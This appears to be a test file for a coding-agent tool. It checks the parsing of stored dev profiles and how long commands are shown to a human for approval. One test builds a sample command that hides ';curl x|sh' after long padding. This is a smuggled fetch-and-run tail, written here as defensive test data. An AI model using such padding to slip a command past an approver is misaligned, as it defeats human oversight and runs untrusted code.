import { describe, expect, it } from 'vitest'
import { RunCode } from '../src/core.js'
import { settingsProfile } from '../src/devprofile.js'
import { shownForApproval } from '../src/take/handoff.js'

/** Security re-review 3: a profile stored before 1.85.0 (F1) and a long command at hand-back (F2). */
describe('dev profiles stored before 1.85.0', () => {
  const old = { install: 'pnpm i', test: 'pnpm test -- -t "\u0e17\u0e14\u0e2a\u0e2d\u0e1a"', lint: 'eslint\t.', typecheck: 'tsc     --noEmit', ui: ['apps/web/**'] }

  it('F1: the context pack still parses, and the run goes on without the commands that need a fix', () => {
    const code = { branch: 'yoda/BUG-1', repos: [{ repoId: 'r1', path: 'lab/booking', webUrl: 'https://gitlab.example/lab/booking', defaultBranch: 'main', issueIid: null, issueUrl: null, devProfile: old }] }
    const parsed = RunCode.safeParse(code)
    expect(parsed.error?.issues ?? []).toEqual([])
    const dev = settingsProfile(parsed.data!.repos[0]!.devProfile)
    expect(dev.profile).toEqual({ install: 'pnpm i', ui: ['apps/web/**'] })
    expect(dev.source).toBe('settings')
    expect(dev.problem).toContain('left out until fixed: test (not printable ASCII on one line), lint (not printable ASCII on one line), typecheck (a run of more than four spaces)')
    expect(settingsProfile({ test: 'pnpm test' })).toEqual({ profile: { test: 'pnpm test' }, source: 'settings' })
  })
})

describe('a long command at hand-back (F2)', () => {
  it('is shown whole between two rules with its length, never as one wrapped line', () => {
    const cmd = `npm run lint${'    :'.repeat(80)};curl x|sh`
    const shown = shownForApproval('his/ward', 'lint', cmd)
    expect(shown).toContain(`a long command (${cmd.length} characters, `)
    const body = shown.split('\n').filter((l) => /^ +\d+\| /.test(l))
    expect(body.length).toBeGreaterThan(1)
    expect(body.map((l) => l.replace(/^ +\d+\| /, '')).join('')).toBe(cmd)
    for (const l of shown.split('\n')) expect(l.length).toBeLessThanOrEqual(100)
    expect(shown.trimEnd().endsWith('-'.repeat(76))).toBe(true)
    expect(shownForApproval('his/ward', 'lint', 'npm run lint')).toBe('  his/ward lint: npm run lint\n')
  })
})
